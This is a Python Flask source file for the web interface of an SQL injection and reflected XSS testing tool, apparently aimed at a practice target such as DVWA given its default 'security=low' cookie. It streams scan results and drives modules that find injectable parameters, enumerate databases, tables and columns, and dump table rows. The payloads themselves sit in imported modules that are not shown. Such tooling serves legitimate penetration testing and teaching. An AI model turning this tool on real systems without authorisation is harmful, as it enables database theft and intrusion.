"""Flask web UI for the SQL injection & XSS testing tool."""

import sys
import os
import json
import queue
import threading

from flask import Flask, render_template, request, Response, stream_with_context

# Make sure project root is importable
sys.path.insert(0, os.path.dirname(__file__))

from core.utils import parse_cookie_string, extract_url_params
from core.detector import run_detection
from core.exploiter import run_exploitation, _find_column_count, _find_string_column, _get_db_info, _list_databases, _list_tables, _list_columns_with_types, _dump_table
from core.xss_detector import detect_xss
from core.detector import DetectionResult

app = Flask(__name__)

DEFAULT_COOKIE = "PHPSESSID=fu2ui12uo6cn256vet33enoag5; security=low"


# ---------------------------------------------------------------------------
# SSE streaming helpers
# ---------------------------------------------------------------------------

def _sse(data: dict) -> str:
    return f"data: {json.dumps(data, ensure_ascii=False)}\n\n"


def _msg(q: queue.Queue, kind: str, text: str):
    q.put({"type": kind, "text": text})


# ---------------------------------------------------------------------------
# Routes
# ---------------------------------------------------------------------------

@app.route("/")
def index():
    return render_template("index.html", default_cookie=DEFAULT_COOKIE)


@app.route("/scan", methods=["POST"])
def scan():
    data = request.get_json()
    url = (data.get("url") or "").strip()
    cookie_str = (data.get("cookie") or DEFAULT_COOKIE).strip()
    mode = data.get("mode", "sqli")  # "sqli" | "xss"
    timeout = int(data.get("timeout", 10))

    if not url:
        return {"error": "URL is required"}, 400

    cookies = parse_cookie_string(cookie_str)
    base_url, params = extract_url_params(url)

    if not params:
        return {"error": "No GET parameters found in URL"}, 400

    q: queue.Queue = queue.Queue()

    def worker():
        try:
            if mode == "sqli":
                _run_sqli(q, base_url, params, cookies, timeout)
            else:
                _run_xss(q, base_url, params, cookies, timeout)
        except Exception as e:
            q.put({"type": "error", "text": str(e)})
        finally:
            q.put({"type": "done"})

    t = threading.Thread(target=worker, daemon=True)
    t.start()

    def stream():
        while True:
            item = q.get()
            yield _sse(item)
            if item.get("type") == "done":
                break

    return Response(stream_with_context(stream()), mimetype="text/event-stream")


# ---------------------------------------------------------------------------
# Exploit endpoint (called after detection)
# ---------------------------------------------------------------------------

@app.route("/exploit", methods=["POST"])
def exploit():
    data = request.get_json()
    url = (data.get("url") or "").strip()
    cookie_str = (data.get("cookie") or DEFAULT_COOKIE).strip()
    param = data.get("param", "")
    method = data.get("method", "error")
    payload_used = data.get("payload_used", "'")
    timeout = int(data.get("timeout", 10))

    cookies = parse_cookie_string(cookie_str)
    base_url, params = extract_url_params(url)
    q: queue.Queue = queue.Queue()

    detection = DetectionResult(
        param=param,
        method=method,
        baseline_response="",
        payload_used=payload_used,
    )

    def worker():
        try:
            _run_exploit_detail(q, detection, base_url, params, cookies, timeout)
        except Exception as e:
            q.put({"type": "error", "text": str(e)})
        finally:
            q.put({"type": "done"})

    threading.Thread(target=worker, daemon=True).start()

    def stream():
        while True:
            item = q.get()
            yield _sse(item)
            if item.get("type") == "done":
                break

    return Response(stream_with_context(stream()), mimetype="text/event-stream")


# ---------------------------------------------------------------------------
# Dump endpoint
# ---------------------------------------------------------------------------

@app.route("/dump", methods=["POST"])
def dump():
    data = request.get_json()
    url = (data.get("url") or "").strip()
    cookie_str = (data.get("cookie") or DEFAULT_COOKIE).strip()
    param = data.get("param", "")
    n_cols = int(data.get("n_cols", 2))
    str_col = int(data.get("str_col", 0))
    db = data.get("db", "")
    table = data.get("table", "")
    timeout = int(data.get("timeout", 10))

    cookies = parse_cookie_string(cookie_str)
    base_url, params = extract_url_params(url)
    q: queue.Queue = queue.Queue()

    def worker():
        try:
            cols = _list_columns_with_types(base_url, params, param, db, table, n_cols, str_col, cookies, timeout)
            if not cols:
                q.put({"type": "error", "text": f"Could not enumerate columns for '{table}'"})
                return
            rows = _dump_table(base_url, params, param, db, table, cols, n_cols, str_col, cookies, timeout)
            q.put({"type": "dump_result", "table": table, "columns": [c[0] for c in cols], "rows": rows})
        except Exception as e:
            q.put({"type": "error", "text": str(e)})
        finally:
            q.put({"type": "done"})

    threading.Thread(target=worker, daemon=True).start()

    def stream():
        while True:
            item = q.get()
            yield _sse(item)
            if item.get("type") == "done":
                break

    return Response(stream_with_context(stream()), mimetype="text/event-stream")


# ---------------------------------------------------------------------------
# Internal scan workers
# ---------------------------------------------------------------------------

def _run_sqli(q: queue.Queue, base_url, params, cookies, timeout):
    _msg(q, "section", "SQL 注入参数扫描")
    _msg(q, "info", f"目标参数: {list(params.keys())}")

    results = []
    for param in params:
        _msg(q, "info", f"测试参数: {param!r}")
        from core.detector import detect_error_based, detect_boolean_based, detect_time_based

        r = detect_error_based(base_url, params, param, cookies, timeout)
        if r:
            results.append(r)
            _msg(q, "vuln", f"[错误型] 参数 '{param}' 存在 SQL 注入 | payload: {r.payload_used!r}")
            continue

        r = detect_boolean_based(base_url, params, param, cookies, timeout)
        if r:
            results.append(r)
            _msg(q, "vuln", f"[布尔型] 参数 '{param}' 存在 SQL 注入 | payload: {r.payload_used!r}")
            continue

        r = detect_time_based(base_url, params, param, cookies, timeout)
        if r:
            results.append(r)
            _msg(q, "vuln", f"[时间型] 参数 '{param}' 存在 SQL 注入 | payload: {r.payload_used!r}")
            continue

        _msg(q, "warn", f"参数 '{param}' 未检测到 SQL 注入")

    if results:
        q.put({
            "type": "sqli_detected",
            "results": [
                {"param": r.param, "method": r.method, "payload_used": r.payload_used}
                for r in results
            ],
        })
        _msg(q, "success", f"检测完成！共发现 {len(results)} 个可注入参数")
    else:
        _msg(q, "warn", "未发现 SQL 注入漏洞")


def _run_xss(q: queue.Queue, base_url, params, cookies, timeout):
    _msg(q, "section", "反射型 XSS 检测")
    _msg(q, "info", f"目标参数: {list(params.keys())}")

    import payloads
    import re

    severity_map = {
        "script-block":    "CRITICAL",
        "event-handler":   "HIGH",
        "js-uri":          "HIGH",
        "tag-attribute":   "MEDIUM",
        "plain-reflection":"LOW",
    }

    found = []
    for param in params:
        _msg(q, "info", f"测试参数: {param!r}")
        from core.utils import make_request

        injected = dict(params)
        injected[param] = payloads.XSS_MARKER
        resp, _ = make_request(base_url, injected, cookies, timeout)
        if resp is None or payloads.XSS_MARKER not in resp.text:
            _msg(q, "warn", f"参数 '{param}' 未反射，跳过")
            continue

        _msg(q, "info", f"参数 '{param}' 存在反射，测试 payload...")

        for label, template in payloads.XSS_PAYLOADS:
            payload = template.replace("{marker}", payloads.XSS_MARKER)
            injected2 = dict(params)
            injected2[param] = payload
            resp2, _ = make_request(base_url, injected2, cookies, timeout)
            if resp2 is None or payloads.XSS_MARKER not in resp2.text:
                continue

            from core.xss_detector import _check_reflection
            detection = _check_reflection(resp2.text, payloads.XSS_MARKER)
            if detection is None:
                continue
            context, evidence = detection
            if context == "plain-reflection":
                has_raw = bool(re.search(
                    r'<[^>]*' + re.escape(payloads.XSS_MARKER) + r'|'
                    + re.escape(payloads.XSS_MARKER) + r'[^<]*>',
                    resp2.text
                ))
                if not has_raw:
                    continue

            severity = severity_map.get(context, "INFO")
            found.append({"param": param, "label": label, "payload": payload,
                          "context": context, "severity": severity, "evidence": evidence[:120]})
            _msg(q, "vuln", f"[{severity}] 参数 '{param}' | {label} | {context} | {evidence[:80]!r}")

    if found:
        q.put({"type": "xss_detected", "results": found})
        _msg(q, "success", f"XSS 检测完成！共发现 {len(found)} 个向量")
    else:
        _msg(q, "warn", "未发现可利用的反射型 XSS 漏洞")


def _run_exploit_detail(q, detection, base_url, params, cookies, timeout):
    _msg(q, "section", f"利用阶段 — 参数: {detection.param!r}")

    n_cols = _find_column_count(base_url, params, detection.param, cookies, timeout)
    if not n_cols:
        _msg(q, "warn", "ORDER BY 列数检测失败，使用默认值 2")
        n_cols = 2
    else:
        _msg(q, "info", f"列数: {n_cols}")

    str_col = _find_string_column(base_url, params, detection.param, n_cols, cookies, timeout)
    if str_col is None:
        _msg(q, "error", "未找到可用字符串列，无法继续利用")
        return
    _msg(q, "info", f"字符串列索引: {str_col}")

    db_info = _get_db_info(base_url, params, detection.param, n_cols, str_col, cookies, timeout)
    q.put({"type": "db_info", "data": db_info})
    _msg(q, "info", f"数据库: {db_info.get('Database')}  版本: {db_info.get('Version')}")

    databases = _list_databases(base_url, params, detection.param, n_cols, str_col, cookies, timeout)
    current_db = db_info.get("Database", "")
    _msg(q, "info", f"可访问数据库: {databases}")

    schema = {}
    for table in _list_tables(base_url, params, detection.param, current_db, n_cols, str_col, cookies, timeout):
        cols = _list_columns_with_types(base_url, params, detection.param, current_db, table, n_cols, str_col, cookies, timeout)
        schema[table] = [{"name": c[0], "type": c[1]} for c in cols]
        _msg(q, "info", f"表 '{table}': {[c[0] for c in cols]}")

    q.put({
        "type": "exploit_result",
        "db_info": db_info,
        "databases": databases,
        "current_db": current_db,
        "schema": schema,
        "n_cols": n_cols,
        "str_col": str_col,
        "param": detection.param,
    })
    _msg(q, "success", f"Schema 枚举完成！共 {len(schema)} 张表")


if __name__ == "__main__":
    print("\n  [*] Web UI 已启动 → http://127.0.0.1:5000\n")
    app.run(debug=True, threaded=True, port=5000)
